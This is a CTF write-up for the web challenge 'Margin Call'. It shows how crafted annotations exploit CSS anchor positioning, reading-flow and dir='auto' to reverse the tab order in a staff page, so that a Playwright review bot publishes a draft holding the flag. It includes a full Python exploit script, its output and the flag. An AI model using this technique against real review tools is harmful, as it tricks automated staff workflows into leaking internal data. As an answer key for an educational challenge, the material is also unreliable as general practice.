# Margin Call — web (id 70, standard)

Margin Call is a whitebox web challenge by opxp, with a client service at `https://web-margin-call.challenges.bsides.shellmates.club` and a staff portal at `https://review-web-margin-call.challenges.bsides.shellmates.club`. The description sets the scene:

> our multilingual review team handles source passages and internal notes
> usually the editor knows which actions belong in the margin
> submit a case and see whether the workflow agrees

The *Marginalia* application is a multilingual editorial review platform. A client creates a case, adds annotations to it (source excerpts, terminology, context), and submits it to the review team. A Playwright bot then opens the case in the staff interface (`/staff/cases/<id>`) and saves a reply from the editor. The flag is never present on the client side: it is injected into the staff-side draft as `Internal reference: {FLAG}`. The whole point is to make the bot click "Send reply" instead of "Save internal", so that the draft gets published into the conversation visible to the client.

## The bot, the form, and the first button

The `dist.zip` archive contains the entire application: `challenge/app/main.py` with the client and staff FastAPI routes, the `staff_case.html` and `case_detail.html` templates, the stylesheet `challenge/app/static/review.css`, the Playwright worker `bot/worker.py`, and a `docker-compose.yml` with the `web` (client), `review` (staff), `queue` and `bot` services.

In `bot/worker.py`, `review(case_id)` logs in to the staff origin with the `moderator` account, opens `/staff/cases/<id>`, focuses the `#review-message` textarea (which already holds the draft containing the flag), then presses **Tab** followed by **Enter**:

```python
await page.locator('#review-message').focus()
await page.keyboard.press('Tab')
async with page.expect_response(lambda r: r.request.method == 'POST'
        and r.url.endswith(f'/staff/cases/{int(case_id)}/respond')):
    await page.keyboard.press('Enter')
```

In `staff_case.html`, the textarea is followed by two buttons tied to the same `#moderator-response` form:

```html
<button class="tray-btn save" type="submit" form="moderator-response"
        name="mode" value="draft"><strong>Save internal</strong>...</button>
<button class="tray-btn send" type="submit" form="moderator-response"
        name="mode" value="publish"><strong>Send reply</strong>...</button>
```

In DOM order, "Save internal" is the first button. A plain Tab from the textarea therefore selects `mode=draft`, and `staff_respond()` creates a message with `visibility='internal'`: the client sees nothing. For the flag to leak, keyboard focus must reach **"Send reply"** (`mode=publish`). In other words, we need to manipulate the staff interface's tab order using data we control, since our annotations are rendered in that page.

## The CSS that reverses the tab order

The `review.css` stylesheet deliberately uses two recent CSS features. First, every `.context-pin` — the small orange pins in the annotation cards and in the summary — carries `anchor-name: --review-control`. When several elements share the same `anchor-name`, the browser picks the last one in DOM order, here the pin of the last annotation. The action tray is then positioned against that anchor:

```css
.action-tray{
  position: fixed;
  position-anchor: --review-control;
  position-area: top right;
  position-try-fallbacks: flip-block, flip-inline, flip-block flip-inline;
  container-type: anchored;
}
.action-row{
  display:flex;
  flex-direction:row;
  reading-flow:flex-visual;
}
@container anchored(fallback: flip-block flip-inline){
  .action-row{flex-direction:row-reverse}
}
```

`reading-flow: flex-visual` tells the browser that the tab order follows the **visual** order of the flex container, not the DOM order. If the action tray lands in the composite fallback `flip-block flip-inline`, the `@container anchored(fallback: flip-block flip-inline)` rule applies, `.action-row` switches to `row-reverse`, and "Send reply" becomes the first button reachable with Tab. The bot then presses `mode=publish` and publishes the draft containing the flag.

## Forcing both overflows with six annotations

The first step was to reproduce the worker locally with Docker/uvicorn and test the staff page in Chromium 143+ with Playwright 1.57, the Dockerfile version. With simple annotations, Tab selects "Save internal" as expected: nothing happens. We need to understand how to force the exact composite fallback `flip-block flip-inline`, rather than a plain `flip-block`.

The annotation grid is defined as follows:

```css
.reference-cards{
  display:grid;
  grid-template-columns:repeat(2,minmax(0,1fr));
  grid-auto-flow:row dense;
  ...
}
.reference-snippet[data-kind="source"]{grid-column:span 2}
```

The `terminology` and `context` kinds take one column, while `source` spans both. To place the last annotation in DOM order (the one used as the anchor) at the very top of the viewport, we send six annotations in this order: `terminology`, then four `source`, then `context`. With `grid-auto-flow: row dense`, the sixth annotation (`context`, one column) is moved into the hole in the first row, column 2: it ends up at the top right. Its pin sits around `y = 121`, so the tray's preferred "above" placement (166 px tall) would overflow the top of the viewport. The `flip-block` fallback therefore applies and puts the tray below the anchor.

On the first attempt, however, the plain `flip-block` fallback alone did not trigger the container query. The tray is 224 px wide and still fit on the right side of the 1000 px viewport (Playwright launches Chromium with `--hide-scrollbars`, so the usable width is 1000 px rather than 985 px). We also had to force a horizontal overflow.

The lever comes from `dir="auto"` on each annotation heading in `staff_case.html`:

```html
<header class="reference-heading" dir="auto">
  <span class="context-pin"></span>
  <span class="reference-title">{{ mark.heading }}</span>
</header>
```

If the last annotation's title is in Arabic, `dir="auto"` switches the header to RTL; the pin, the first flex item, ends up against the **right** edge of the card, around `x ≈ 915`. The action tray placed to the right of the anchor would then overflow (`929 + 224 > 1000`), making the composite `flip-block flip-inline` fallback the only valid one. The `@container anchored(fallback: flip-block flip-inline)` rule fires, `.action-row` becomes `row-reverse`, and Tab from `#review-message` reaches "Send reply". Local verification in Chromium/Playwright 143.0.7499.4 confirms the tray is in `row-reverse`, the focused element after Tab has value `publish`, and the bot's Enter publishes the staff draft to the client side.

## The exploit script

The script `challenges/web/margin-call/solve.py` automates the whole chain: it creates a random client account, creates a case, adds the six annotations (the last one titled `نص عربي`), submits it to the review queue, then polls the client page `/cases/<id>` looking for `shellmates{...}`.

```python
#!/usr/bin/env python3
"""Margin Call (web, id 70) — exploit du bot de revue via CSS reading-flow.

Principe :
  - On crée un compte client, un cas avec 6 annotations.
  - Le worker (Playwright, Chromium >= 143) ouvre /staff/cases/<id>, focalise
    #review-message, appuie sur Tab puis Entrée.
  - La barre d'actions (.action-tray) est ancrée (CSS anchor positioning) au
    DERNIER .context-pin de la page (dernière annotation, ordre DOM).
    Avec une grille dense et une dernière annotation placée dans la case
    en haut à droite, la position préférée « top right » déborde en haut :
    le fallback flip-block s'applique.
    La @container anchored(fallback: ...) passe alors .action-row en
    row-reverse, et reading-flow:flex-visual inverse l'ordre de tabulation :
    Tab depuis le textarea atteint « Send reply » (mode=publish) au lieu de
    « Save internal » (mode=draft).
  - Le bot publie donc le brouillon préparé côté staff, qui contient le flag,
    dans la conversation visible par le client.
"""
import re
import sys
import time
import secrets
import requests

BASE = "https://web-margin-call.challenges.bsides.shellmates.club"
SESSION = requests.Session()
SESSION.headers["User-Agent"] = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0 Safari/537.36"


def token_from(html: str) -> str:
    m = re.search(r'name="token" value="([^"]+)"', html)
    if not m:
        raise RuntimeError("CSRF token introuvable")
    return m.group(1)


def get(path):
    r = SESSION.get(BASE + path, timeout=20)
    r.raise_for_status()
    return r


def post(path, data, allow_redirects=True):
    r = SESSION.post(BASE + path, data=data, timeout=20, allow_redirects=allow_redirects)
    return r


def main():
    username = "k_" + secrets.token_hex(5)
    password = "M4rginCall-" + secrets.token_hex(8)
    print(f"[*] Compte client : {username}")

    html = get("/register").text
    post("/register", {"username": username, "password": password, "token": token_from(html)})

    html = get("/cases/new").text
    r = post("/cases/new", {
        "subject": "Localization review",
        "source_lang": "en",
        "target_lang": "fr",
        "brief": "Please review the terminology and context of this localization case.",
        "token": token_from(html),
    }, allow_redirects=True)
    m = re.search(r"/cases/(\d+)", r.url)
    if not m:
        raise RuntimeError("Impossible de déterminer l'id du cas")
    case_id = int(m.group(1))
    print(f"[*] Cas créé : #{case_id}")

    # Ordre important pour la grille CSS (grid-auto-flow: row dense) :
    #   1) terminology (1 colonne) -> row1 col1
    #   2..5) source (2 colonnes) -> rangées suivantes
    #   6) context (1 colonne) -> grâce au dense, remplit row1 col2 !
    # Le dernier .context-pin (dernier dans le DOM) se retrouve alors tout en
    # haut (y ~ 121 < 166 = hauteur du tray), ce qui force le fallback flip-block.
    # Le dernier titre est en arabe : l'attribut dir="auto" du <header> passe en
    # RTL, la broche (.context-pin) est alors placée à DROITE de la carte
    # (x ~ 915). Avec hide-scrollbars (largeur de viewport 1000), le placement
    # ci-dessous à droite (x ~ 929 + 224 = 1153) déborde : flip-block seul ne
    # suffit plus, il faut aussi flip-inline -> fallback composite
    # « flip-block flip-inline » qui déclenche la @container anchored(...).
    annotations = [
        ("terminology", "Term one", "Short excerpt."),
        ("source", "Source one", "Short excerpt."),
        ("source", "Source two", "Short excerpt."),
        ("source", "Source three", "Short excerpt."),
        ("source", "Source four", "Short excerpt."),
        ("context", "نص عربي", "Short excerpt."),
    ]
    for kind, heading, excerpt in annotations:
        html = get(f"/cases/{case_id}").text
        post(f"/cases/{case_id}/annotations", {
            "heading": heading,
            "excerpt": excerpt,
            "kind": kind,
            "token": token_from(html),
        })
    print("[*] 6 annotations ajoutées (grille dense, dernière en haut à droite)")

    html = get(f"/cases/{case_id}").text
    post(f"/cases/{case_id}/submit", {"token": token_from(html)})
    print("[*] Cas soumis à la file de revue ; attente du bot...")

    deadline = time.time() + 90
    while time.time() < deadline:
        html = get(f"/cases/{case_id}").text
        m = re.search(r"shellmates\{[^}]+\}", html)
        if m:
            flag = m.group(0)
            print(f"[+] Flag récupéré : {flag}")
            return flag
        time.sleep(2)

    print("[-] Le flag n'est pas apparu dans la conversation du client (timeout).")
    return None


if __name__ == "__main__":
    flag = main()
    sys.exit(0 if flag else 1)
```

## Against the remote service

We simply run:

```bash
cd challenges/web/margin-call
python3 solve.py
```

The condensed real output looks like this:

```text
[*] Compte client : k_509730924b
[*] Cas créé : #11
[*] 6 annotations ajoutées (grille dense, dernière en haut à droite)
[*] Cas soumis à la file de revue ; attente du bot...
[+] Flag récupéré : shellmates{th3_m4rg1n_m4d3_th3_c4ll}
```

The message published by the bot is the full staff draft:

```text
Reviewer checklist for localization QA.

Case 11: Localization review
Internal reference: shellmates{th3_m4rg1n_m4d3_th3_c4ll}

Please confirm terminology and context before replying to the client.
```

The flag is therefore:

```text
shellmates{th3_m4rg1n_m4d3_th3_c4ll}
```
